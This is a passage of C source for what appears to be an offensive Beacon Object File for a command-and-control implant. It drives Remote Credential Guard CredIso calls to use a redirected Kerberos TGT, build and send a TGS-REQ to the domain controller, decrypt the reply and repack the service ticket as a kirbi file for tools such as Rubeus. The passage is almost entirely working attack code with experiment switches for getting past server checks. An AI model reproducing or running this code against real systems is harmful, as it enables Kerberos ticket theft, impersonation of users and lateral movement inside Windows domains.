        !ctcOut->Checksum.Asn1Buffer || ctcOut->Checksum.Length == 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: ComputeTgsChecksum refused (CallId=0x%X Status=0x%X)",
            ctcOut->CallId, ctcOut->Status);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: checksum %u bytes", ctcOut->Checksum.Length);
    //success breadcrumbs are verbose-only; the quiet contract is the header
    //line, named errors, and the kirbi block
    DGB_DBG("[DGB] kerbtgs: ComputeTgsChecksum succeeded (%u bytes)",
        ctcOut->Checksum.Length);
    kt_dbg_hexdump("checksum", (const uint8_t*)ctcOut->Checksum.Asn1Buffer,
        ctcOut->Checksum.Length, 0, ctcOut->Checksum.Length);

    //diagnostic: is the returned checksum the UNKEYED md5 of the body? type 7
    //(rsa-md5) takes no key, so a match proves the server never touched the
    //CG key blob for CTC - CARA is then its first real use (see blog: the TGT
    //session key IS a CG-encrypted blob, the CredIso calls exist for exactly
    //this unwrap). a MISMATCH means the server keyed it after all and the blob
    //already works - then CARA's inputs are the problem, not the key.
    //(skipped when ktctype selects a non-md5 type)
#ifndef DGB_PROD
    if (ctcInput.ChecksumType == 7)
    {
        //peel the 16-byte digest out of KERB_CHECKSUM:
        //30 len A0 03 02 01 07 A1 len 04 10 <digest>
        const uint8_t* ck = (const uint8_t*)ctcOut->Checksum.Asn1Buffer;
        uint32_t ckLen = ctcOut->Checksum.Length;
        uint8_t tag; uint32_t c, l, off;
        const uint8_t* digest = NULL;
        uint32_t digestLen = 0;
        off = 0;
        if (kt_tlv(ck, ckLen, &off, &tag, &c, &l) && tag == 0x30) {
            uint32_t fOff = c, fEnd = c + l;
            while (fOff < fEnd) {
                if (!kt_tlv(ck, fEnd, &fOff, &tag, &c, &l)) break;
                if (tag == 0xA1) {
                    uint32_t oc = 0, ol = 0;
                    if (kt_tlv_inner(ck, ckLen, c, l, 0x04, &oc, &ol)) {
                        digest = ck + oc;
                        digestLen = ol;
                    }
                    break;
                }
            }
        }
        uint8_t localMd5[16];
        if (digest && digestLen == 16 && kt_md5(tgsBody.data, tgsBody.length, localMd5)) {
            if (MSVCRT$memcmp(localMd5, digest, 16) == 0) {
                DGB_DBG("[DGB] kerbtgs: checksum == md5(body): UNKEYED - CTC did not exercise the CG key blob");
            } else {
                DGB_DBG("[DGB] kerbtgs: checksum != md5(body): the server KEYED it - key blob works");
            }
        } else {
            DGB_DBG("[DGB] kerbtgs: checksum md5-check skipped (digest=%p len=%u)",
                (void*)digest, digestLen);
        }
    }

#endif
    // --------------------------------------------------------
    //call 2: RemoteCallKerbCreateApReqAuthenticator (0x103)
    // --------------------------------------------------------

    //client identity: NT-PRINCIPAL + proc user, realm = proc domain.
    //NOTE: the redirected TGT belongs to the PROCESS user (the reference's
    //GetUserNameExW is the same source) - the machine account only
    //authenticates the CredSSP session. ktcname:<user> (experiment knob) overrides
    wchar_t userRealmW[256];
    kt_wcopy(userRealmW, procDomain, 256);
    for (wchar_t* p = userRealmW; *p; p++) {
        if (*p >= L'a' && *p <= L'z') *p -= 32;
    }

    const wchar_t* caraUser = g_ktCname[0] ? g_ktCname : procUser;

    DGB_IUM_UNICODE_STRING usUserName;
    usUserName.Length = (uint16_t)(kt_wlen(caraUser) * 2);
    usUserName.MaximumLength = usUserName.Length + 2;
    usUserName.Buffer = (wchar_t*)caraUser;

    DGB_IUM_UNICODE_STRING usClientRealm;
    usClientRealm.Length = (uint16_t)(kt_wlen(userRealmW) * 2);
    usClientRealm.MaximumLength = usClientRealm.Length + 2;
    usClientRealm.Buffer = userRealmW;
    DGB_DBG("[DGB] kerbtgs: CARA identity cname='%ls'%s realm='%ls'",
        caraUser, g_ktCname[0] ? " (ktcname override)" : "", userRealmW);

    DGB_KERBISO_INTERNAL_NAME clientName;
    MSVCRT$memset(&clientName, 0, sizeof(clientName));
    clientName.NameType = 1;  //kerb_NT_PRINCIPAL
    clientName.NameCount = 1;
    clientName.Names = &usUserName;

    LARGE_INTEGER skewTime;
    MSVCRT$memset(&skewTime, 0, sizeof(skewTime));

    //authorization-data list: the reference encodes a single zeroed
    //PKERB_AUTHORIZATION_DATA element (ad-type 0, empty ad-data):
    //30 0B 30 09 A0 03 02 01 00 A1 02 04 00
    //ktauth:empty (experiment knob) sends a bare empty SEQUENCE instead
    uint8_t refAuthData[13] = { 0x30, 0x0B, 0x30, 0x09, 0xA0, 0x03, 0x02, 0x01, 0x00,
                                0xA1, 0x02, 0x04, 0x00 };
    uint8_t emptyAuthData[2] = { 0x30, 0x00 };
    DGB_KERBISO_ASN1_DATA authDataAsn1;
    MSVCRT$memset(&authDataAsn1, 0, sizeof(authDataAsn1));
    if (g_ktAuthEmpty) {
        authDataAsn1.Length = sizeof(emptyAuthData);
        authDataAsn1.Asn1Buffer = (char*)emptyAuthData;
    } else {
        authDataAsn1.Length = sizeof(refAuthData);
        authDataAsn1.Asn1Buffer = (char*)refAuthData;
    }

    //ktcksum:null (experiment knob) sends a NULL GssChecksum - the IDL marks it
    //optional; isolates whether the server chokes on the checksum blob itself
    DGB_KERBISO_ASN1_DATA gssChecksumAsn1;
    MSVCRT$memset(&gssChecksumAsn1, 0, sizeof(gssChecksumAsn1));
    gssChecksumAsn1.Length = ctcOut->Checksum.Length;
    gssChecksumAsn1.Asn1Buffer = ctcOut->Checksum.Asn1Buffer;

    DGB_KERB_MES_CARA_INPUT caraInput;
    MSVCRT$memset(&caraInput, 0, sizeof(caraInput));
    caraInput.CallId = RemoteCallKerbCreateApReqAuthenticator;
    caraInput.EncryptionKey = &credisoKey;
    caraInput.SequenceNumber = 0xDEADBEEF;  //matches the reference
    caraInput.ClientName = &clientName;
    caraInput.ClientRealm = &usClientRealm;
    caraInput.SkewTime = &skewTime;
    caraInput.SubKey = NULL;
    caraInput.AuthData = &authDataAsn1;
    caraInput.GssChecksum = g_ktCksumNull ? NULL : &gssChecksumAsn1;
    caraInput.KeyUsage = KU_TgsReqPaAuthenticator;  //7

    DGB_KERB_MES_CARA_OUTPUT* caraOut = NULL;
    kt_dbg_hexdump("credkey", g_ktCiKeyBytes, credisoKeyLen, 0, credisoKeyLen);
    DGB_DBG("[DGB] kerbtgs: preflight CARA: CallId=0x%X seq=%u keyUsage=%u encKey=%p clientName=%p realm=%p skew=%p subKey=%p authData=%p checksum=%p",
        caraInput.CallId, caraInput.SequenceNumber, caraInput.KeyUsage,
        (void*)caraInput.EncryptionKey, (void*)caraInput.ClientName,
        (void*)caraInput.ClientRealm, (void*)caraInput.SkewTime,
        (void*)caraInput.SubKey, (void*)caraInput.AuthData, (void*)caraInput.GssChecksum);
    DGB_DBG("[DGB] kerbtgs: preflight CARA: name(type=%d count=%u names=%p) realmLen=%u authDataLen=%u checksumLen=%d",
        caraInput.ClientName->NameType, caraInput.ClientName->NameCount,
        (void*)caraInput.ClientName->Names,
        caraInput.ClientRealm->Length, caraInput.AuthData->Length,
        caraInput.GssChecksum ? (int)caraInput.GssChecksum->Length : -1);
    DGB_DBG("[DGB] kerbtgs: CreateApReqAuthenticator invocation");
    if (KT_GATE(10, "CreateApReqAuthenticator CredIso call (0x103)")) {
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }
    if (!dgb_kerbiso_call(&caraInput, (void**)&caraOut, tssspCtxHigh, 10)) {
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }

    if (caraOut->CallId != RemoteCallKerbCreateApReqAuthenticator ||
        caraOut->Status != 0 || caraOut->KerbProtocolError != 0 ||
        !caraOut->Authenticator.Asn1Buffer || caraOut->Authenticator.Length == 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: CreateApReqAuthenticator refused (CallId=0x%X Status=0x%X KerbProtocolError=0x%X)",
            caraOut->CallId, caraOut->Status, caraOut->KerbProtocolError);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: authenticator %u bytes", caraOut->Authenticator.Length);
    DGB_DBG("[DGB] kerbtgs: CreateApReqAuthenticator succeeded (%u bytes)",
        caraOut->Authenticator.Length);

    // --------------------------------------------------------
    //build AP-REQ ([APPLICATION 14]) and the TGS-REQ ([APPLICATION 12])
    // --------------------------------------------------------

    DGB_BUFFER apReq = {0};
    {
        //AP-REQ fields per RFC 4120 / the reference's KERB_AP_REQUEST:
        //pvno [0], msg-type [1], ap-options [2], ticket [3], authenticator [4]
        DgbDerEncodeIntegerTagged(&apReq, 0xA0, 5);   //pvno
        DgbDerEncodeIntegerTagged(&apReq, 0xA1, 14);  //msg-type AP-REQ

        //ap-options [2]: all-zero bitstring (32 bits)
        uint8_t apOpts[4] = { 0, 0, 0, 0 };
        DgbDerEncodeBitStringTagged(&apReq, 0xA2, apOpts, 32);

        //ticket [3]: the TGT's raw Ticket TLV from the KRB-CRED
        DgbBufAppendByte(&apReq, 0xA3);
        DgbBufAppendDerLen(&apReq, krbcred.tktRawLen);
        DgbBufAppend(&apReq, krbcred.tktRaw, krbcred.tktRawLen);

        //authenticator [4]: the EncryptedData DER from call 2
        DgbBufAppendByte(&apReq, 0xA4);
        DgbBufAppendDerLen(&apReq, caraOut->Authenticator.Length);
        DgbBufAppend(&apReq, (uint8_t*)caraOut->Authenticator.Asn1Buffer,
                    caraOut->Authenticator.Length);
    }

    //wrap in [APPLICATION 14] EXPLICIT (contains the full inner SEQUENCE TLV)
    DGB_BUFFER apReqApp = {0};
    {
        DGB_BUFFER apSeq = {0};
        DgbBufAppendByte(&apSeq, 0x30);
        DgbBufAppendDerLen(&apSeq, apReq.length);
        DgbBufAppend(&apSeq, apReq.data, apReq.length);
        DgbBufAppendByte(&apReqApp, 0x6E);  //application 14 constructed
        DgbBufAppendDerLen(&apReqApp, apSeq.length);
        DgbBufAppend(&apReqApp, apSeq.data, apSeq.length);
        DgbBufFree(&apSeq);
    }
    DgbBufFree(&apReq);

    //PA-PAC-OPTIONS: SEQUENCE { pac_flags [0] = BranchAware }
    //(kerb_pac_opt_BranchAware = bit 1 -> 0x02 LE -> 0x40 on the wire after
    //the bitstring bit reversal; the reference's kerb_set_bitstring32)
    DGB_BUFFER pacOpts = {0};
    {
        DGB_BUFFER inner = {0};
        uint8_t pacFlags[4] = { 0x40, 0x00, 0x00, 0x00 };
        DgbDerEncodeBitStringTagged(&inner, 0xA0, pacFlags, 32);
        DgbBufAppendByte(&pacOpts, 0x30);
        DgbBufAppendDerLen(&pacOpts, inner.length);
        DgbBufAppend(&pacOpts, inner.data, inner.length);
        DgbBufFree(&inner);
    }

    //TGS-REQ: [APP 12] SEQ { pvno[1]=5, msg-type[2]=12, padata[3], req-body[4] }
    DGB_BUFFER tgsReq = {0};
    DGB_BUFFER tgsContent = {0};
    {
        DgbDerEncodeIntegerTagged(&tgsContent, 0xA1, 5);
        DgbDerEncodeIntegerTagged(&tgsContent, 0xA2, 12);

        //padata [3] SEQUENCE OF PA-DATA
        DGB_BUFFER padata = {0};
        {
            //PA-DATA 1: PA-TGS-REQ (type 1) = the AP-REQ
            DGB_BUFFER pa = {0};
            DgbDerEncodeIntegerTagged(&pa, 0xA1, 1);
            DgbDerEncodeOctetStringTagged(&pa, 0xA2, apReqApp.data, apReqApp.length);
            DgbBufAppendByte(&padata, 0x30);
            DgbBufAppendDerLen(&padata, pa.length);
            DgbBufAppend(&padata, pa.data, pa.length);
            DgbBufFree(&pa);
        }
        {
            //PA-DATA 2: PA-PAC-OPTIONS (type 167)
            DGB_BUFFER pa = {0};
            DgbDerEncodeIntegerTagged(&pa, 0xA1, 167);
            DgbDerEncodeOctetStringTagged(&pa, 0xA2, pacOpts.data, pacOpts.length);
            DgbBufAppendByte(&padata, 0x30);
            DgbBufAppendDerLen(&padata, pa.length);
            DgbBufAppend(&padata, pa.data, pa.length);
            DgbBufFree(&pa);
        }
        //padata [3] = SEQUENCE OF PA-DATA (explicit tag wraps the SEQ-OF TLV)
        DGB_BUFFER paSeq = {0};
        DgbBufAppendByte(&paSeq, 0x30);
        DgbBufAppendDerLen(&paSeq, padata.length);
        DgbBufAppend(&paSeq, padata.data, padata.length);
        DgbBufAppendByte(&tgsContent, 0xA3);
        DgbBufAppendDerLen(&tgsContent, paSeq.length);
        DgbBufAppend(&tgsContent, paSeq.data, paSeq.length);
        DgbBufFree(&padata);
        DgbBufFree(&paSeq);

        //req-body [4]
        DgbBufAppendByte(&tgsContent, 0xA4);
        DgbBufAppendDerLen(&tgsContent, tgsBody.length);
        DgbBufAppend(&tgsContent, tgsBody.data, tgsBody.length);
    }
    //[APP 12] EXPLICIT: wraps the full inner SEQUENCE TLV
    DGB_BUFFER tgsReqSeq = {0};
    DgbBufAppendByte(&tgsReqSeq, 0x30);
    DgbBufAppendDerLen(&tgsReqSeq, tgsContent.length);
    DgbBufAppend(&tgsReqSeq, tgsContent.data, tgsContent.length);
    DgbBufFree(&tgsContent);
    DgbBufAppendByte(&tgsReq, 0x6C);  //application 12 constructed
    DgbBufAppendDerLen(&tgsReq, tgsReqSeq.length);
    DgbBufAppend(&tgsReq, tgsReqSeq.data, tgsReqSeq.length);
    DgbBufFree(&tgsReqSeq);
    DgbBufFree(&tgsBody);
    DgbBufFree(&pacOpts);

    if (tgsReq.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not build the TGS-REQ");
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: TGS-REQ %u bytes, dispatching to the KDC (realm %s)", tgsReq.length, domainA);

    // --------------------------------------------------------
    //send to KDC
    // --------------------------------------------------------

    if (KT_GATE(17, "TGS-REQ to the KDC")) {
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsReq);
        return FALSE;
    }

    DGB_BUFFER tgsRep = {0};
    if (!DgbKdcSendRequest(&tgsReq, domainW, g_dgbKdcOverride[0] ? g_dgbKdcOverride : NULL, &tgsRep)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KDC send unsuccessful");
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsReq);
        return FALSE;
    }

    //KRB_ERR_RESPONSE_TOO_BIG (52) is not a rejection - it's the standard
    //"response too large for UDP - retrying over TCP" signal. resend the SAME
    //request over TCP, exactly like the AS-REQ path (kdc_send_tcp frames and
    //sizes the response dynamically, multi-KB TGS-REP is fine)
    if (tgsRep.length > 0 && tgsRep.data[0] == 0x7E &&
        kt_krb_error_code(tgsRep.data, tgsRep.length) == 52) {
        DGB_DBG("[DGB] kerbtgs: KRB_ERR_RESPONSE_TOO_BIG - resending over TCP");
        DgbBufFree(&tgsRep);
        if (!DgbKdcSendRequestTcp(&tgsReq, domainW, g_dgbKdcOverride[0] ? g_dgbKdcOverride : NULL, &tgsRep)) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KDC send unsuccessful (TCP retry)");
            dgb_midl_user_free(caraOut);
            dgb_midl_user_free(ctcOut);
            DgbTsFreeRemoteGuardCreds(rg);
            DgbBufFree(&apReqApp);
            DgbBufFree(&tgsReq);
            return FALSE;
        }
    }
    DgbBufFree(&tgsReq);

    //KRB-ERROR?
    if (tgsRep.length > 0 && tgsRep.data[0] == 0x7E) {
        int errCode = kt_krb_error_code(tgsRep.data, tgsRep.length);
        const char* errName = kt_krb_err_str(errCode);
        if (errName) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KRB-ERROR %d (%s)", errCode, errName);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KRB-ERROR %d (RFC 4120)", errCode);
        }
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }

    if (tgsRep.length < 4 || tgsRep.data[0] != 0x6D) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: unrecognised KDC response tag=0x%02X len=%u",
            tgsRep.length > 0 ? tgsRep.data[0] : 0, tgsRep.length);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: TGS-REP received (%u bytes)", tgsRep.length);

    // --------------------------------------------------------
    //peel the TGS-REP: crealm [3], cname [4], ticket [5], enc-part [6]
    // --------------------------------------------------------

    if (KT_GATE(18, "TGS-REP peel")) {
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }

    const uint8_t* tktRaw = NULL;
    const uint8_t* encDataTlv = NULL;
    uint32_t tktRawLen = 0, encDataTlvLen = 0;
    char crealmA[128] = {0};
    KERB_PRINCIPAL_NAME cname = {0};
    BOOL cnameOk = FALSE;

    {
        uint8_t tag; uint32_t c, l, off;
        off = 0;
        //[APPLICATION 13] EXPLICIT SEQUENCE
        if (kt_tlv(tgsRep.data, tgsRep.length, &off, &tag, &c, &l) && tag == 0x6D &&
            kt_tlv_inner(tgsRep.data, tgsRep.length, c, l, 0x30, &c, &l)) {
            uint32_t fOff = c, fEnd = c + l;
            while (fOff < fEnd) {
                if (!kt_tlv(tgsRep.data, fEnd, &fOff, &tag, &c, &l)) break;
                if (tag == 0xA3) {
                    //crealm [3] GeneralString
                    uint32_t sc = 0, sl = 0;
                    if (kt_tlv_inner(tgsRep.data, tgsRep.length, c, l, 0x1B, &sc, &sl) &&
                        sl > 0 && sl < sizeof(crealmA)) {
                        MSVCRT$memcpy(crealmA, tgsRep.data + sc, sl);
                        crealmA[sl] = 0;
                    }
                } else if (tag == 0xA4) {
                    //cname [4] PrincipalName (content = its SEQUENCE TLV)
                    cnameOk = kt_parse_principal_name(tgsRep.data + c, l, &cname);
                } else if (tag == 0xA5) {
                    //ticket [5]: content = the full Ticket TLV
                    tktRaw = tgsRep.data + c;
                    tktRawLen = l;
                } else if (tag == 0xA6) {
                    //enc-part [6]: content = the full EncryptedData SEQUENCE TLV
                    encDataTlv = tgsRep.data + c;
                    encDataTlvLen = l;
                }
            }
        }
    }

    if (!tktRaw || !encDataTlv || !crealmA[0] || !cnameOk) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: TGS-REP peel unsuccessful (ticket=%p encpart=%p crealm=%d cname=%d)",
            (void*)tktRaw, (void*)encDataTlv, crealmA[0] != 0, cnameOk);
        kt_free_principal_name(&cname);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }

    // --------------------------------------------------------
    //call 3: RemoteCallKerbUnpackKdcReplyBody (0x105)
    // --------------------------------------------------------

    DGB_KERBISO_ASN1_DATA encDataAsn1;
    MSVCRT$memset(&encDataAsn1, 0, sizeof(encDataAsn1));
    encDataAsn1.Length = encDataTlvLen;
    encDataAsn1.Asn1Buffer = (char*)encDataTlv;

    DGB_KERB_MES_UKRB_INPUT ukrbInput;
    MSVCRT$memset(&ukrbInput, 0, sizeof(ukrbInput));
    ukrbInput.CallId = RemoteCallKerbUnpackKdcReplyBody;
    ukrbInput.EncryptedData = &encDataAsn1;
    ukrbInput.Key = &credisoKey;
    ukrbInput.StrengthenKey = NULL;
    ukrbInput.Pdu = 0;
    ukrbInput.KeyUsage = KU_TgsRepEncryptedPart;  //8

    DGB_KERB_MES_UKRB_OUTPUT* ukrbOut = NULL;
    DGB_DBG("[DGB] kerbtgs: preflight UKRB: CallId=0x%X pdu=%u keyUsage=%u encData=%p(Len=%u Buf=%p) key=%p strengthen=%p",
        ukrbInput.CallId, ukrbInput.Pdu, ukrbInput.KeyUsage,
        (void*)ukrbInput.EncryptedData, ukrbInput.EncryptedData->Length,
        (void*)ukrbInput.EncryptedData->Asn1Buffer,
        (void*)ukrbInput.Key, (void*)ukrbInput.StrengthenKey);
    DGB_DBG("[DGB] kerbtgs: UnpackKdcReplyBody invocation");
    if (KT_GATE(20, "UnpackKdcReplyBody CredIso call (0x105)")) {
        kt_free_principal_name(&cname);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }
    if (!dgb_kerbiso_call(&ukrbInput, (void**)&ukrbOut, tssspCtxHigh, 20)) {
        kt_free_principal_name(&cname);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }

    if (ukrbOut->CallId != RemoteCallKerbUnpackKdcReplyBody ||
        ukrbOut->Status != 0 || ukrbOut->KerbProtocolError != 0 ||
        !ukrbOut->ReplyBody.Asn1Buffer || ukrbOut->ReplyBody.Length == 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: UnpackKdcReplyBody refused (CallId=0x%X Status=0x%X KerbProtocolError=0x%X)",
            ukrbOut->CallId, ukrbOut->Status, ukrbOut->KerbProtocolError);
        dgb_midl_user_free(ukrbOut);
        kt_free_principal_name(&cname);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: reply body %u bytes", ukrbOut->ReplyBody.Length);
    DGB_DBG("[DGB] kerbtgs: UnpackKdcReplyBody succeeded (%u bytes)",
        ukrbOut->ReplyBody.Length);

    // --------------------------------------------------------
    //decode the EncTGSRepPart
    // --------------------------------------------------------

    KT_TGSREPPART part;
    if (!kt_decode_enckdcreppart((const uint8_t*)ukrbOut->ReplyBody.Asn1Buffer,
            ukrbOut->ReplyBody.Length, &part)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not decode EncTGSRepPart");
        kt_free_principal_name(&part.sname);
        dgb_midl_user_free(ukrbOut);
        kt_free_principal_name(&cname);
        dgb_midl_user_free(caraOut);
        dgb_midl_user_free(ctcOut);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&apReqApp);
        DgbBufFree(&tgsRep);
        return FALSE;
    }

    // --------------------------------------------------------
    //repack as KRB-CRED (kirbi) - mirrors tsssp_rdpear_send_kerb_request_reformat
    // --------------------------------------------------------

    //EncryptedKrbCredInfo ::= [APPLICATION 29] SEQUENCE {
    //  ticket-info [0] SEQUENCE OF KrbCredInfo }
    DGB_BUFFER encCredInfo = {0};
    {
        DGB_BUFFER tinfo = {0};

        //key [0] EncryptionKey (the new service ticket's session key).
        //[0] wraps the full EncryptionKey SEQUENCE TLV - without the inner
        //SEQUENCE the kirbi is structurally invalid (rubeus/lsa reject it)
        {
            DGB_BUFFER keyFields = {0};
            DgbDerEncodeIntegerTagged(&keyFields, 0xA0, part.keytype);
            DgbDerEncodeOctetStringTagged(&keyFields, 0xA1, part.key, part.keyLen);
            DGB_BUFFER keySeq = {0};
            DgbBufAppendByte(&keySeq, 0x30);
            DgbBufAppendDerLen(&keySeq, keyFields.length);
            DgbBufAppend(&keySeq, keyFields.data, keyFields.length);
            DgbBufFree(&keyFields);
            DgbBufAppendByte(&tinfo, 0xA0);
            DgbBufAppendDerLen(&tinfo, keySeq.length);
            DgbBufAppend(&tinfo, keySeq.data, keySeq.length);
            DgbBufFree(&keySeq);
        }

        //prealm [1] (client realm from the outer TGS-REP)
        DgbDerEncodeGeneralStringTagged(&tinfo, 0xA1, crealmA);

        //pname [2] PrincipalName (client name from the outer TGS-REP)
        {
            DGB_BUFFER pnDer = {0};
            if (DgbKrbEncodePrincipalName(&cname, &pnDer)) {
                DgbBufAppendByte(&tinfo, 0xA2);
                DgbBufAppendDerLen(&tinfo, pnDer.length);
                DgbBufAppend(&tinfo, pnDer.data, pnDer.length);
            }
            DgbBufFree(&pnDer);
        }

        //flags [3] KerberosFlags
        if (part.flagsPresent) {
            DgbDerEncodeBitStringTagged(&tinfo, 0xA3, part.flags, 32);
        }

        //authtime [4]: skip (not present in repack input, matches reference)

        //starttime [5], endtime [6], renew-till [7]: raw generalized time values
        if (part.starttimeLen > 0) {
            DgbBufAppendByte(&tinfo, 0xA5);
            DgbBufAppendDerLen(&tinfo, part.starttimeLen + 2);
            DgbBufAppendByte(&tinfo, 0x18);
            DgbBufAppendDerLen(&tinfo, part.starttimeLen);
            DgbBufAppend(&tinfo, part.starttime, part.starttimeLen);
        }
        if (part.endtimeLen > 0) {
            DgbBufAppendByte(&tinfo, 0xA6);
            DgbBufAppendDerLen(&tinfo, part.endtimeLen + 2);
            DgbBufAppendByte(&tinfo, 0x18);
            DgbBufAppendDerLen(&tinfo, part.endtimeLen);
            DgbBufAppend(&tinfo, part.endtime, part.endtimeLen);
        }
        if (part.renewuntilLen > 0) {
            DgbBufAppendByte(&tinfo, 0xA7);
            DgbBufAppendDerLen(&tinfo, part.renewuntilLen + 2);
            DgbBufAppendByte(&tinfo, 0x18);
            DgbBufAppendDerLen(&tinfo, part.renewuntilLen);
            DgbBufAppend(&tinfo, part.renewuntil, part.renewuntilLen);
        }

        //srealm [8]
        if (part.srealm[0]) {
            DgbDerEncodeGeneralStringTagged(&tinfo, 0xA8, part.srealm);
        }

        //sname [9] PrincipalName
        if (part.snamePresent) {
            DGB_BUFFER pnDer = {0};
            if (DgbKrbEncodePrincipalName(&part.sname, &pnDer)) {
                DgbBufAppendByte(&tinfo, 0xA9);
                DgbBufAppendDerLen(&tinfo, pnDer.length);
                DgbBufAppend(&tinfo, pnDer.data, pnDer.length);
            }
            DgbBufFree(&pnDer);
        }

        //wrap: KrbCredInfo element SEQUENCE, then ticket-info [0]
        //SEQUENCE OF, then the EncKrbCredPart SEQUENCE, then [APPLICATION 29]
        //(matches the reference's asn1_encode_kerb(KERB_ENCRYPTED_CRED_PDU))
        DGB_BUFFER credInfo = {0};
        DgbBufAppendByte(&credInfo, 0x30);
        DgbBufAppendDerLen(&credInfo, tinfo.length);
        DgbBufAppend(&credInfo, tinfo.data, tinfo.length);
        DgbBufFree(&tinfo);

        DGB_BUFFER seqOf = {0};
        DgbBufAppendByte(&seqOf, 0x30);
        DgbBufAppendDerLen(&seqOf, credInfo.length);
        DgbBufAppend(&seqOf, credInfo.data, credInfo.length);
        DgbBufFree(&credInfo);

        DGB_BUFFER ticketInfo = {0};
        DgbBufAppendByte(&ticketInfo, 0xA0);
        DgbBufAppendDerLen(&ticketInfo, seqOf.length);
        DgbBufAppend(&ticketInfo, seqOf.data, seqOf.length);
        DgbBufFree(&seqOf);

        DGB_BUFFER credSeq = {0};
        DgbBufAppendByte(&credSeq, 0x30);
        DgbBufAppendDerLen(&credSeq, ticketInfo.length);
        DgbBufAppend(&credSeq, ticketInfo.data, ticketInfo.length);
        DgbBufFree(&ticketInfo);

        DgbBufAppendByte(&encCredInfo, 0x7D);  //application 29 constructed
        DgbBufAppendDerLen(&encCredInfo, credSeq.length);
        DgbBufAppend(&encCredInfo, credSeq.data, credSeq.length);
        DgbBufFree(&credSeq);
    }

    //KRB-CRED ::= [APPLICATION 22] EXPLICIT SEQUENCE { pvno[0], msg-type[1],
    //  tickets[2] SEQUENCE OF Ticket, enc-part[3] EncryptedData }
    DGB_BUFFER kirbi = {0};
    {
        DGB_BUFFER credContent = {0};
        DgbDerEncodeIntegerTagged(&credContent, 0xA0, 5);   //pvno
        DgbDerEncodeIntegerTagged(&credContent, 0xA1, 22);  //msg-type KRB-CRED

        //tickets [2]: SEQUENCE OF { outer TGS-REP ticket raw TLV }
        {
            DGB_BUFFER tktSeq = {0};
            DgbBufAppendByte(&tktSeq, 0x30);
            DgbBufAppendDerLen(&tktSeq, tktRawLen);
            DgbBufAppend(&tktSeq, tktRaw, tktRawLen);
            DgbBufAppendByte(&credContent, 0xA2);
            DgbBufAppendDerLen(&credContent, tktSeq.length);
            DgbBufAppend(&credContent, tktSeq.data, tktSeq.length);
            DgbBufFree(&tktSeq);
        }

        //enc-part [3]: EncryptedData SEQUENCE { etype [0] = 0, cipher [2] = EncCredInfo }
        {
            DGB_BUFFER edFields = {0};
            DgbDerEncodeIntegerTagged(&edFields, 0xA0, 0);
            DgbDerEncodeOctetStringTagged(&edFields, 0xA2, encCredInfo.data, encCredInfo.length);
            DGB_BUFFER ed = {0};
            DgbBufAppendByte(&ed, 0x30);
            DgbBufAppendDerLen(&ed, edFields.length);
            DgbBufAppend(&ed, edFields.data, edFields.length);
            DgbBufFree(&edFields);
            DgbBufAppendByte(&credContent, 0xA3);
            DgbBufAppendDerLen(&credContent, ed.length);
            DgbBufAppend(&credContent, ed.data, ed.length);
            DgbBufFree(&ed);
        }

